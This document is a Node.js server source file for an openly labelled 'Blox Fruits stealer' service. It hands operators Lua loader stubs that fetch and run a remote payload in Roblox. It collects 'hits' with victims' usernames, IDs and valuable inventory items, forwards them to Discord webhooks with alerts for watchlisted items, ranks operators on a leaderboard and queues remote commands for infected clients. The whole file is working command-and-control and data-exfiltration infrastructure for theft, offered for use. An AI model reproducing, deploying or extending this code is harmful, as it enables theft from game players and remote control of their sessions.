const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

let CFG = {};
try { CFG = JSON.parse(fs.readFileSync(path.join(__dirname, 'env.json'), 'utf8')); } catch {}

const PORT = process.env.SERVER_PORT || process.env.PORT || CFG.PORT || 3000;
const BASE = (process.env.BASE_URL || CFG.BASE_URL || `http://localhost:${PORT}`).replace(/\/$/, '');
const CID = process.env.DISCORD_CLIENT_ID || CFG.DISCORD_CLIENT_ID || '';
const CSEC = process.env.DISCORD_CLIENT_SECRET || CFG.DISCORD_CLIENT_SECRET || '';
const DATA_DIR = process.env.DATA_DIR || CFG.DATA_DIR || path.join(__dirname, 'data');
const DB_PATH = path.join(DATA_DIR, 'db.json');
const LUA_PATH = path.join(__dirname, 'lua', 'remote.lua');

const fresh = () => ({ users: [], scripts: [], hits: [], cmds: [], sessions: [] });
let db = (() => { try { return JSON.parse(fs.readFileSync(DB_PATH, 'utf8')); } catch { return fresh(); } })();
const save = () => { fs.mkdirSync(DATA_DIR, { recursive: true }); fs.writeFileSync(DB_PATH, JSON.stringify(db, null, 1)); };
const uid = () => crypto.randomUUID();

const send = (res, code, b, t = 'text/plain') => { res.writeHead(code, { 'content-type': t, 'access-control-allow-origin': '*' }); res.end(b); };
const json = (res, c, o) => send(res, c, JSON.stringify(o), 'application/json');
const ck = (r) => Object.fromEntries((r.headers.cookie || '').split(';').map(c => c.trim().split('=')));
const me = (r) => { const t = ck(r).sid; if (!t) return null; const s = db.sessions.find(x => x.token === t); return s ? db.users.find(u => u.id === s.userId) || null : null; };
const body = (r) => new Promise(z => { let d = ''; r.on('data', c => { d += c; if (d.length > 2e6) r.destroy(); }); r.on('end', () => { try { z(JSON.parse(d || '{}')); } catch { z({}); } }); });

const rl = new Map();
const limited = (id) => {
	const n = Date.now(), a = (rl.get(id) || []).filter(t => n - t < 60000);
	if (a.length >= 20) return true; a.push(n); rl.set(id, a); return false;
};

const stubFor = (s) =>
`-- 4mmarScriptsOnTop
-- Blox Fruits stealer — do not edit
getgenv().UUID = "${s.id}"
getgenv().USERNAME = "${s.robloxUser}"
loadstring(game:HttpGet("${BASE}/api/load?id=${s.id}"))()`;

async function postEmbed(wh, embed, ping) {
	const url = 'https://discord.com/api/webhooks/' + wh.replace(/^https:\/\/discord(app)?\.com\/api\/webhooks\//, '');
	const r = await fetch(url, {
		method: 'POST', headers: { 'content-type': 'application/json' },
		body: JSON.stringify({ content: ping ? '@everyone' : undefined, allowed_mentions: { parse: ping ? ['everyone'] : [] }, embeds: [embed] }),
	});
	return r.ok;
}

function buildEmbed(s, b) {
	const matched = (b.inventory || []).filter(n => (s.watchlist || []).includes(n));
	const e = {
		title: '4mmarScriptsOnTop — Hit',
		color: matched.length ? 0xff2b2b : 0x266cff,
		thumbnail: { url: b.avatar || '' },
		fields: [
			{ name: 'Player Info', value: `**${b.displayName}**\n\`${b.username}\`\nID: \`${b.userId}\`\nAcc: ${b.accountAge}d`, inline: true },
			{ name: 'Status', value: `Lvl: **${b.level || '?'}**\nFruit: **${b.fruit || 'none'}**\nKey: \`${s.id.slice(0, 8)}\``, inline: true },
			{ name: 'Valuable Items', value: (b.inventory || []).slice(0, 20).join(', ') || 'none' },
			{ name: 'Join Script', value: '```lua\ngetgenv().USERNAME = "' + b.username + '"\ngetgenv().UUID = "' + s.id + '"\nloadstring(game:HttpGet("' + BASE + '/api/load?id=' + s.id + '"))()\n```' },
		],
		footer: { text: '4mmarScriptsOnTop' }, timestamp: new Date().toISOString(),
	};
	if (matched.length) e.fields.unshift({ name: '⚠ WATCHLIST HIT', value: matched.join(', ') });
	return { e, matched };
}

http.createServer(async (req, res) => {
	const u = new URL(req.url, BASE), p = u.pathname, user = me(req), m = req.method;

	if (p === '/' || p === '/index.html') return send(res, 200, fs.readFileSync(path.join(__dirname, 'public', 'index.html')), 'text/html');
	if (p === '/favicon.ico') return send(res, 204, '');

	if (p === '/auth/login') {
		res.writeHead(302, { location: 'https://discord.com/oauth2/authorize?' + new URLSearchParams({ client_id: CID, redirect_uri: BASE + '/auth/callback', response_type: 'code', scope: 'identify' }) });
		return res.end();
	}

	if (p === '/auth/callback') {
		const code = u.searchParams.get('code');
		if (!code) return send(res, 400, 'no code');
		const t = await fetch('https://discord.com/api/v10/oauth2/token', {
			method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' },
			body: new URLSearchParams({ client_id: CID, client_secret: CSEC, grant_type: 'authorization_code', code, redirect_uri: BASE + '/auth/callback' }),
		}).then(r => r.json());
		if (!t.access_token) return send(res, 400, 'token failed');
		const prof = await fetch('https://discord.com/api/v10/users/@me', { headers: { authorization: 'Bearer ' + t.access_token } }).then(r => r.json());
		let us = db.users.find(x => x.id === prof.id);
		if (!us) { us = { id: prof.id, name: prof.username, avatar: prof.avatar ? `https://cdn.discordapp.com/avatars/${prof.id}/${prof.avatar}.png` : '', created: Date.now() }; db.users.push(us); }
		const tok = uid(); db.sessions.push({ token: tok, userId: us.id }); save();
		res.writeHead(302, { 'set-cookie': `sid=${tok}; Path=/; HttpOnly; SameSite=Lax; Max-Age=2592000`, location: '/' });
		return res.end();
	}

	if (p === '/logout') {
		db.sessions = db.sessions.filter(s => s.token !== ck(req).sid); save();
		res.writeHead(302, { 'set-cookie': 'sid=; Max-Age=0; Path=/', location: '/' }); return res.end();
	}

	if (p === '/api/me') {
		if (!user) return json(res, 401, {});
		const mine = db.scripts.filter(s => s.userId === user.id);
		return json(res, 200, {
			user: { name: user.name, avatar: user.avatar },
			scripts: mine.map(s => ({ ...s, stub: stubFor(s) })),
			hits: db.hits.filter(h => mine.some(s => s.id === h.scriptId)).slice(-40).reverse(),
			leaderboard: db.users.map(x => ({ name: x.name, hits: db.hits.filter(h => db.scripts.some(s => s.id === h.scriptId && s.userId === x.id)).length })).sort((a, b) => b.hits - a.hits).slice(0, 10),
		});
	}

	if (p === '/api/scripts' && m === 'POST') {
		if (!user) return json(res, 401, {});
		const b = await body(req);
		if (!b.robloxUser) return json(res, 400, {});
		const s = { id: uid(), userId: user.id, game: b.game || 'bloxfruits', webhook: b.webhook || '', robloxUser: b.robloxUser, watchlist: Array.isArray(b.watchlist) ? b.watchlist : [], active: true, created: Date.now(), lastUsed: 0 };
		db.scripts.push(s); save();
		return json(res, 200, { script: { ...s, stub: stubFor(s) } });
	}

	if (p.startsWith('/api/scripts/') && m === 'DELETE') {
		if (!user) return json(res, 401, {});
		db.scripts = db.scripts.filter(s => !(s.id === p.split('/')[3] && s.userId === user.id)); save();
		return json(res, 200, {});
	}

	if (p.endsWith('/revoke') && m === 'POST') {
		if (!user) return json(res, 401, {});
		const s = db.scripts.find(x => x.id === p.split('/')[3] && x.userId === user.id);
		if (!s) return json(res, 404, {});
		s.active = !s.active; save();
		return json(res, 200, { active: s.active });
	}

	if (p === '/api/load') {
		const s = db.scripts.find(x => x.id === u.searchParams.get('id'));
		if (!s) return send(res, 401, "-- 4mmarScriptsOnTop\nwarn('4mmarScriptsOnTop: link isn\\'t for you')");
		if (!s.active) return send(res, 200, "-- 4mmarScriptsOnTop\nwarn('4mmarScriptsOnTop: script revoked')");
		if (limited(s.id)) return send(res, 429, "-- 4mmarScriptsOnTop\nwarn('rate limited, wait 60s')");
		s.lastUsed = Date.now(); save();
		return send(res, 200, fs.readFileSync(LUA_PATH, 'utf8').replace(/__BASE__/g, BASE));
	}

	if (p === '/api/hit' && m === 'POST') {
		const s = db.scripts.find(x => x.id === u.searchParams.get('id'));
		if (!s || !s.active) return json(res, 200, { ok: false });
		const b = await body(req);
		const { e, matched } = buildEmbed(s, b);
		let ok = false;
		if (s.webhook) ok = await postEmbed(s.webhook, e, matched.length > 0).catch(() => false);
		db.hits.push({ id: uid(), scriptId: s.id, username: b.username, displayName: b.displayName, inventory: b.inventory || [], matched, at: Date.now(), delivered: ok });
		save();
		return json(res, 200, { ok: true });
	}

	if (p === '/api/cmd' && m === 'POST') {
		if (!user) return json(res, 401, {});
		const b = await body(req);
		db.cmds.push({ id: uid(), scriptId: b.scriptId, action: b.action, payload: b.payload || {} }); save();
		return json(res, 200, {});
	}

	if (p === '/api/cmd' && m === 'GET') {
		const id = u.searchParams.get('id');
		const q = db.cmds.filter(c => c.scriptId === id);
		if (q.length) db.cmds = db.cmds.filter(c => c.scriptId !== id), save();
		return json(res, 200, { cmds: q.map(c => ({ action: c.action, payload: c.payload })) });
	}

	return send(res, 404, 'not found');
}).listen(PORT, () => console.log('4mmarScriptsOnTop on ' + BASE));
